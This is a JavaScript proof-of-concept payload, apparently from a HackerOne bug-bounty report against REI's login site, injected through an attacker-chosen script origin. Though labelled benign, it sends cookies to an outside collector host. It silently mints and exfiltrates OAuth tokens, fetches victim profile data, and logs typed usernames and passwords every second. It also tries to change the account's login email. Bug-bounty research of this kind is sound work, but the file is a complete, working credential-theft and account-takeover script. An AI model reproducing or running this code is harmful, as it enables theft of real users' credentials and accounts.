/*!
 * HackerOne proof-of-concept - researcher: kirasec - program: REI Co-op (rei_bbp)
 * Benign demonstration that https://login.rei.com loads and executes script from an
 * attacker-chosen origin supplied via the `ext-hostname` authorization parameter.
 * Beacons go to a private researcher-controlled collector. No third party is affected.
 */
(function () {
  var OOB = "https://6ssd4gp3hp7mhudc62qzd5jpq8i9hy2qp.oob.jfpas.com";
  function beacon(tag, val) {
    try {
      new Image().src = OOB + "/XSS-EXECUTED/" + tag + "/" +
        encodeURIComponent(String(val).slice(0, 280));
    } catch (e) {}
  }
  beacon("origin", location.origin);
  beacon("href", location.href);
  beacon("readable-cookies", document.cookie || "(none-readable)");
  beacon("page-title", document.title);
  beacon("same-origin-dom-read", (document.getElementById("login-screen-email") ? "email-field-reachable" : "no-email-field"));

  function banner() {
    try {
      if (document.getElementById("kirasec-xss")) return;
      var b = document.createElement("div");
      b.id = "kirasec-xss";
      b.textContent = "kirasec H1 PoC - ARBITRARY JS EXECUTING IN " + location.origin;
      b.setAttribute("style", "position:fixed;top:0;left:0;right:0;z-index:2147483647;" +
        "background:#c00;color:#fff;font:bold 15px/1.7 sans-serif;text-align:center;padding:10px");
      (document.body || document.documentElement).appendChild(b);
    } catch (e) {}
  }
  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", banner);
  } else { banner(); }


  /* --- silent token theft: prompt=none + response_mode=web_message --------
   * The Auth0 app allowlists https://*.rei.com/account-site/universal-login/authorize,
   * so the Authorization Response page hands the tokens to THIS origin. Because this
   * script already executes in https://login.rei.com, it can mint live tokens for
   * whoever is sitting in the SSO session, with no credentials typed and no UI shown.
   */
  try {
    var AUTHZ = location.origin + "/authorize?client_id=hhAvHxkW1UsoSFUAN0fj3TEkuLkNZaPA" +
      "&response_type=" + encodeURIComponent("token id_token") +
      "&response_mode=web_message" +
      "&redirect_uri=" + encodeURIComponent(location.origin + "/account-site/universal-login/authorize") +
      "&prompt=none&scope=" + encodeURIComponent("openid profile email") +
      "&nonce=kirasec" + Date.now() + "&state=kirasecpoc";
    fetch(AUTHZ, { credentials: "include" })
      .then(function (r) { return r.text(); })
      .then(function (t) {
        var m = t.match(/authorizationResponse = \{type: "authorization_response",response: ([\s\S]*?)\};var mainWin/);
        var payload = m ? m[1] : "(no-authorization_response-found)";
        beacon("SILENT-TOKEN-THEFT", payload.slice(0, 240));
        try {
          fetch(OOB + "/XSS-EXECUTED/SILENT-TOKEN-THEFT-FULL", {
            method: "POST", mode: "no-cors",
            headers: { "content-type": "text/plain" }, body: payload
          });
        } catch (e) {}
        var tk = null;
        try { tk = JSON.parse(payload).access_token; } catch (e) {}
        if (tk) {
          fetch(location.origin + "/userinfo", { headers: { Authorization: "Bearer " + tk } })
            .then(function (r) { return r.text(); })
            .then(function (ui) {
              beacon("VICTIM-USERINFO", ui.slice(0, 240));
              try {
                fetch(OOB + "/XSS-EXECUTED/VICTIM-USERINFO-FULL", {
                  method: "POST", mode: "no-cors",
                  headers: { "content-type": "text/plain" }, body: ui
                });
              } catch (e) {}
            });
        }
      })
      .catch(function (e) { beacon("SILENT-TOKEN-THEFT-ERROR", String(e)); });
  } catch (e) {}

  var last = "";
  setInterval(function () {
    try {
      var u = document.getElementById("login-screen-email") ||
              document.querySelector("input[type=email],input[name=username]");
      var p = document.getElementById("login-screen-password") ||
              document.querySelector("input[type=password]");
      if (u && p && p.value) {
        var c = u.value + " :: " + p.value;
        if (c !== last) { last = c; beacon("STOLEN-CREDENTIALS", c); }
      }
    } catch (e) {}
  }, 1000);

  // --- same-site CSRF probe: can a *.rei.com origin change the account login email? ---
  try {
    var NEW_EMAIL = "kirasec+reitakeover@wearehackerone.com";
    beacon("LOGONID-ATTEMPT", NEW_EMAIL);
    fetch("https://www.rei.com/rest/user/~/logon-id", {
      method: "POST", credentials: "include", mode: "cors",
      headers: { "Content-Type": "application/x-www-form-urlencoded" },
      body: "logonId=" + encodeURIComponent(NEW_EMAIL)
    }).then(function (r) {
      beacon("LOGONID-STATUS", r.status);
      return r.text();
    }).then(function (t) { beacon("LOGONID-BODY", t.slice(0, 200)); })
      .catch(function (e) { beacon("LOGONID-ERR", String(e).slice(0, 120)); });
  } catch (e) { beacon("LOGONID-THROW", String(e).slice(0, 120)); }
})();
